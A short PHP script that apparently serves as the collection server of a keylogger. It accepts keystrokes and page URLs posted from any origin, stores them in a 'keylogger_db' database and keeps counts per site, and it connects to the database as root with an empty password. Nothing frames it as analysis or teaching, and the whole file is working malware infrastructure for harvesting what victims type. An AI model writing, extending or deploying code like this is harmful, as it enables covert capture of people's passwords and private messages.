<?php
header("Access-Control-Allow-Origin: *");
header("Content-Type: application/json");

$host = "localhost";
$user = "root";
$pass = "";
$db   = "keylogger_db";

$conn = new mysqli($host, $user, $pass, $db);
if ($conn->connect_error) { die(json_encode(["error" => "DB connection failed"])); }

$data = json_decode(file_get_contents("php://input"), true);
$url  = $conn->real_escape_string($data["url"] ?? "unknown");
$keys = $conn->real_escape_string($data["keys"] ?? "");

if ($keys !== "") {
    $conn->query("INSERT INTO keystrokes (url, keys) VALUES ('$url', '$keys')");
    $conn->query("INSERT INTO stats (url, total_keys) VALUES ('$url', 1)
                  ON DUPLICATE KEY UPDATE total_keys = total_keys + 1");
    echo json_encode(["success" => true]);
} else {
    echo json_encode(["success" => false]);
}
$conn->close();
?>
